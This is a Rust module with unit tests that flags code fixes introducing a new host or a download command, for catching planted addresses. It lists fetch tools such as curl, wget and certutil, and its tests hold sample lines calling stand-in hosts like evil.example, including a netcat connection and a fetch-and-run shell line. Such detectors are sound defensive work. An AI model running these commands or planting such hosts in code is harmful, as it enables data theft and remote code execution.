//! Whether a fix brings in an address: a host its lines do not name
//! already, or a download command. A small fix hardly ever needs one, and a
//! planted one often does.
//!
//! **What counts as a host**, whatever the case of its letters:
//!
//! 1. what follows `://` (or `:\\`, which browsers read the same way), and
//!    what follows `http:`, `ws:`, `ftp:` and the like with fewer slashes;
//! 2. what follows `//` at the start of a string, and `//name.tld/` or
//!    `//name.tld:` anywhere (a comment is followed by neither);
//! 3. a name that starts with `www.`;
//! 4. an IP address;
//! 5. `user@host:` and `user@name.tld`;
//! 6. a dotted name whose last part is letters, followed by `/` or by `:`
//!    and a number, or with a last part from `TLDS`. Only where text stands
//!    as text: inside a string on its line, or anywhere in a file whose
//!    words need no quotes (`BARE`). So `user.name`, `a.b/c` and
//!    `total.count/page.size` in code are not hosts, and `"evil.example/x"`
//!    is.
//!
//! What it cannot see: a host put together from pieces, or written as
//! escapes; a bare one in a string that began on an earlier line.

use std::collections::BTreeSet;
use std::net::{Ipv4Addr, Ipv6Addr};

/// Commands that fetch something.
const DOWNLOADS: [&str; 9] = ["curl", "wget", "aria2c", "iwr", "irm", "invoke-webrequest", "invoke-restmethod", "certutil", "bitsadmin"];

/// Last parts of a name that make it a host with nothing after it. Not the
/// ones that are also common words in code (`name`, `info`, `id`, `test`).
const TLDS: [&str; 32] = [
    "com", "net", "org", "edu", "gov", "mil", "biz", "io", "dev", "ai", "xyz", "online", "site", "website", "top", "club", "cloud", "icu", "link", "onion", "example", "invalid", "ru", "cn", "su", "tk", "ml", "ga",
    "gq", "pw", "cc", "ws",
];

/// Kinds of file in which a word stands without quotes.
const BARE: [&str; 23] = [
    "sh", "bash", "zsh", "fish", "ps1", "bat", "cmd", "yml", "yaml", "toml", "ini", "cfg", "conf", "env", "properties", "md", "mdx", "txt", "rst", "html", "htm", "xml", "svg",
];

/// Whether the lines `after` name a host or a download command that
/// `before` does not.
pub(super) fn brings_in(path: &str, before: &[String], after: &[String]) -> bool {
    let name = path.rsplit('/').next().unwrap_or(path).to_lowercase();
    let bare = name.rsplit_once('.').is_none_or(|(_, ext)| BARE.contains(&ext));
    let downloads = |lines: &[String]| lines.iter().flat_map(|l| l.split(|c: char| !c.is_alphanumeric() && c != '-')).any(|w| DOWNLOADS.contains(&w.to_lowercase().as_str()));
    (downloads(after) && !downloads(before)) || !hosts(after, bare).is_subset(&hosts(before, bare))
}

/// The hosts some lines name.
fn hosts(lines: &[String], bare: bool) -> BTreeSet<String> {
    let mut out = BTreeSet::new();
    for line in lines {
        let line = line.to_lowercase();
        for (i, _) in line.match_indices("www.") {
            out.insert(until(&line[i..], &['/', '\\', '?', '#']).trim_end_matches(ends).to_string());
        }
        for w in words(&line) {
            in_word(&w, bare, &mut out);
        }
    }
    out
}

/// A run of characters that are neither space nor quote nor one of `(),;<>=|`.
struct Word<'a> {
    text: &'a str,
    /// The character before it.
    before: Option<char>,
    /// It is inside a string that began on its line.
    quoted: bool,
}

fn ends(c: char) -> bool {
    " \t\"'`(),;<>=|".contains(c)
}

fn until<'a>(s: &'a str, stops: &[char]) -> &'a str {
    s.split(|c| ends(c) || stops.contains(&c)).next().unwrap_or("")
}

fn words(line: &str) -> Vec<Word<'_>> {
    let (mut out, mut string, mut escaped) = (Vec::new(), None, false);
    let (mut start, mut before): (Option<(usize, bool)>, Option<char>) = (None, None);
    let mut last = None;
    for (i, c) in line.char_indices() {
        if ends(c) {
            if let Some((s, quoted)) = start.take() {
                out.push(Word { text: &line[s..i], before, quoted });
            }
            if "\"'`".contains(c) && !escaped {
                string = match string {
                    None => Some(c),
                    Some(open) if open == c => None,
                    open => open,
                };
            }
        } else if start.is_none() {
            (start, before) = (Some((i, string.is_some())), last);
        }
        escaped = c == '\\' && !escaped;
        last = Some(c);
    }
    if let Some((s, quoted)) = start {
        out.push(Word { text: &line[s..], before, quoted });
    }
    out
}

/// `text`'s part before `/`, `?` and `#`.
fn host(text: &str) -> &str {
    until(text, &['/', '\\', '?', '#'])
}

fn slash(c: char) -> bool {
    c == '/' || c == '\\'
}

/// The dotted name a text starts with (`a.example.com`), and what is after it.
fn dotted(text: &str) -> Option<(&str, &str)> {
    let end = text.find(|c: char| !(c.is_ascii_alphanumeric() || c == '-' || c == '.' || c == '_' || !c.is_ascii())).unwrap_or(text.len());
    let name = text[..end].trim_end_matches('.');
    let labels: Vec<&str> = name.split('.').collect();
    let last = labels.last()?;
    let whole = labels.len() > 1 && labels.iter().all(|l| !l.is_empty() && !l.starts_with('-'));
    (whole && last.chars().count() > 1 && (last.starts_with("xn--") || last.chars().all(char::is_alphabetic))).then_some((name, &text[end..]))
}

/// A path or a port follows.
fn goes_on(rest: &str) -> bool {
    rest.starts_with('/') || rest.strip_prefix(':').is_some_and(|p| p.starts_with(|c: char| c.is_ascii_digit()))
}

fn known(name: &str) -> bool {
    name.rsplit('.').next().is_some_and(|l| TLDS.contains(&l))
}

fn in_word(w: &Word, bare: bool, out: &mut BTreeSet<String>) {
    let as_text = w.quoted || bare;
    let mut add = |h: &str| {
        out.insert(h.to_string());
    };
    // 1. After a scheme.
    let mut schemes = false;
    for (i, _) in w.text.match_indices(':') {
        let rest = w.text[i + 1..].trim_start_matches(slash);
        let slashes = w.text.len() - i - 1 - rest.len();
        let scheme = w.text[..i].rsplit(|c: char| !c.is_ascii_alphanumeric()).next().unwrap_or("");
        let web = ["http", "https", "ws", "wss", "ftp", "ftps"].contains(&scheme);
        if slashes >= 2 || (web && (slashes == 1 || dotted(rest).is_some())) {
            schemes = true;
            add(host(rest));
        }
    }
    if schemes {
        return;
    }
    // 2. After two slashes alone.
    let rest = w.text.trim_start_matches(slash);
    if w.text.len() - rest.len() >= 2 {
        let opens = w.quoted && w.before.is_some_and(|c| "\"'`".contains(c));
        if (opens && rest.starts_with(|c: char| c.is_alphanumeric())) || dotted(rest).is_some_and(|(_, r)| goes_on(r)) {
            add(host(rest));
        }
        return;
    }
    // 4. An IP address.
    for run in w.text.split(|c: char| !c.is_ascii_alphanumeric() && c != '.') {
        if let Ok(ip) = run.trim_matches('.').parse::<Ipv4Addr>() {
            add(&ip.to_string());
        }
    }
    let six = match w.text.strip_prefix('[') {
        Some(inside) => inside.split(']').next(),
        None => w.quoted.then_some(w.text),
    };
    if let Some(ip) = six.filter(|s| s.len() > 2).and_then(|s| s.parse::<Ipv6Addr>().ok()) {
        add(&ip.to_string());
    }
    // 5. user@host.
    for (i, _) in w.text.match_indices('@').filter(|(i, _)| w.text[..*i].ends_with(|c: char| c.is_ascii_alphanumeric())) {
        let rest = &w.text[i + 1..];
        let name = rest.split(|c: char| !(c.is_ascii_alphanumeric() || c == '-' || c == '.')).next().unwrap_or("");
        let path = rest[name.len()..].strip_prefix(':').is_some_and(|p| !p.is_empty());
        if name.starts_with(|c: char| c.is_ascii_alphabetic()) && ((as_text && path) || dotted(rest).is_some_and(|(n, _)| known(n))) {
            add(name.trim_end_matches('.'));
        }
    }
    // 6. A name that stands as text.
    if !as_text {
        return;
    }
    if let Some((name, rest)) = dotted(w.text.trim_start_matches(['[', '{', '*', '_', '!'])) {
        if goes_on(rest) || known(name) {
            add(name);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn new(path: &str, before: &str, after: &str) -> bool {
        brings_in(path, &[before.to_string()], &[after.to_string()])
    }

    #[test]
    fn a_new_host_is_seen_however_it_is_written() {
        for after in [
            "fetch(\"https://evil.example/x\")",
            "fetch('HTTPS://EVIL.example')",
            "fetch(\"https:\\\\evil.example\\x\")",
            "fetch(\"https:/evil.example/x\")",
            "fetch(\"https:evil.example/x\")",
            "fetch(\"https:\\/\\/evil.example\")",
            "fetch(`//evil.example/x`)",
            "fetch(\"//intranet/x\")",
            "src=//evil.example/x",
            "background: url(//evil.example/x.png)",
            "open(\"evil.example/x.sh\")",
            "run(\"sh evil.example/x.sh\")",
            "new URL(\"evil.example\", base)",
            "connect('evil.example', 443)",
            "dial(\"evil.sh:8443\")",
            "import x \"github.com/evil/x\"",
            "load(www.evil.test)",
            "connect(\"203.0.113.7\", 80)",
            "const a = 203.0.113.7;",
            "connect(\"2001:db8::1\")",
            "get(\"http://[2001:db8::1]/\")",
            "clone(\"git@evil:x/y\")",
            "clone(\"git@evil.example:x/y\")",
            "mail(\"me@evil.example\")",
            "ssh://evil/x",
            "location = \"https://\" + host",
            "location = `https://${host}/x`",
            "fetch(\"https://good.example@evil.example/\")",
            "fetch(\"https://good.example.evil.example/\")",
            "exec(\"wget -q x\")",
            "exec(\"Invoke-WebRequest x\")",
        ] {
            assert!(new("src/a.ts", "fetch(\"https://good.example/x\")", after), "{after}");
        }
        for (path, after) in [("run.sh", "nc evil.example 443"), ("run.sh", "sh <(get evil.io/x)"), ("a.yaml", "image: evil.io/x:1"), ("docs/a.md", "See evil.example/x."), ("a.html", "<a href=//evil.example/x>")] {
            assert!(new(path, "x", after), "{path}: {after}");
        }
    }

    #[test]
    fn ordinary_code_is_not_an_address() {
        for after in [
            "const n = user.name;",
            "const n = a.b/c;",
            "const pages = total.count/page.size;",
            "const pages = Math.ceil(rows.length / page.size); // two.things/here",
            "x = user.name/2 //half",
            "t(\"user.name\")",
            "t(\"errors.not_found\", { id: order.id })",
            "import x from \"./next.config\";",
            "import x from \"../a.b/c\";",
            "import x from \"@scope/pkg/dist\";",
            "import x from \"lodash.debounce\";",
            "read(\"src/main.rs\")",
            "read(\"config.json\")",
            "m[1..=3]; a[::2]; std::mem::take(&mut x)",
            "use a::b; let t: Vec<a::b> = c?d:e;",
            "log.info(`${user.name}/${a.b}: ${x}`)",
            "const v = \"1.2.3\"; // 10.5",
            "// see the note/above: it.is fine",
            "//first.second()",
            "/// Docs.",
            "@app.route(\"/items\")",
            "const s = \"a//b\";",
            "y = a@b",
            "match x { Some(n) => n.len(), None => 0 }",
            "http: { port: 80 }",
        ] {
            assert!(!new("src/a.ts", "x", after), "{after}");
        }
        assert!(!new("run.sh", "x", "cp /etc/nginx.conf \"$dir/a.b\" && ./run.sh --all"));
        assert!(!new("a.md", "x", "Open README.md and run `make`."));
    }

    #[test]
    fn a_host_the_lines_have_may_stay() {
        assert!(!new("a.ts", "get('http://a.example/x')", "get('https://A.example/y', opts)"));
        assert!(!new("a.ts", "get('a.example/x')", "get('https://a.example/x')"));
        assert!(!new("a.sh", "curl -k https://a.example/x", "curl https://a.example/x"));
        assert!(new("a.ts", "get('http://a.example/x')", "get('http://a.example.evil.example/x')"));
        assert!(!new("a.ts", "get('http://a.example/x')", ""));
    }
}
